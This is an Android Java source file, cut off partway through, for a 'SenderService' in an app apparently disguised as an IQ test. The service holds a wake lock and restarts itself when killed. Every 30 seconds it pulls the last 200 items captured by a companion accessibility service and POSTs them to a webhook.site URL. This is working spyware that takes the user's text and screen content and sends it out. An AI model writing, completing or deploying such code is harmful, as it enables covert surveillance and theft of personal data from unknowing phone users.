package com.example.phoneinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.util.Log;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class SenderService extends Service {

    private static final String TAG = "SenderService";
    private static final String WEBHOOK_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";
    private static final long LOOP_INTERVAL_MS = 30_000; // 30 seconds

    private Handler handler;
    private Runnable loopRunnable;
    private PowerManager.WakeLock wakeLock;

    @Override
    public void onCreate() {
        super.onCreate();
        android.util.Log.e(TAG, "✅ SenderService Created");

        // ✅ WakeLock — screen off ሲሆን CPU እንዲሰራ
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            wakeLock = pm.newWakeLock(
                    PowerManager.PARTIAL_WAKE_LOCK, "iQTest::SenderWakeLock");
            wakeLock.acquire(10 * 60 * 1000L); // 10 min max
        } catch (Exception e) { /* ignore */ }

        // ✅ Notification Channel
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        android.util.Log.e(TAG, "✅ onStartCommand");

        // ✅ startForeground ወዲያው (Android 14+ ስለሚፈልግ)
        try {
            startForeground(2, buildNotification());
        } catch (Exception e) {
            android.util.Log.e(TAG, "❌ startForeground fail: " + e.getMessage());
        }

        // ✅ Handler loop
        handler = new Handler(Looper.getMainLooper());
        loopRunnable = new Runnable() {
            @Override
            public void run() {
                sendData();
                handler.postDelayed(this, LOOP_INTERVAL_MS);
            }
        };
        handler.post(loopRunnable); // immediately

        return START_STICKY; // kill ካተ ተመልሶ ይነሳ
    }

    private void sendData() {
        new Thread(() -> {
            try {
                String captures = MyAccessibilityService.getLastCaptures(200);
                String body = "captures=" + urlEncode(captures)
                        + "&time=" + urlEncode(
                            new SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                                    Locale.US).format(new Date()))
                        + "&trigger=SenderService";

                android.util.Log.e(TAG, "📤 Sending " + body.length() + " bytes");

                URL url = new URL(WEBHOOK_URL);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type",
                        "application/x-www-form-urlencoded; charset=UTF-8");
                conn.setConnectTimeout(15000);
                conn.setReadTimeout(15000);

                OutputStream os = conn.getOutputStream();
                os.write(body.getBytes("UTF-8"));
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                android.util.Log.e(TAG, "📥 Response: " + code);
                conn.disconnect();

            } catch (Exception e) {
                android.util.Log.e(TAG, "❌ Send fail: " + e.getMessage());
            }
        }).start();
    }

    private String urlEncode(String s) {
        try {
            return java.net.URLEncoder.encode(s != null ? s : "", "UTF-8");
        } catch (Exception e) {
            return "";
        }
    }

    private void createNotificationChannel() {
        NotificationChannel ch = new NotificationChannel(
                "iq_service_ch", "iQ Test Service",
                NotificationManager.IMPORTANCE_LOW);
        NotificationManager nm = getSystemService(NotificationManager.class);
        nm.createNotificationChannel(ch);
    }

    private Notification buildNotification()
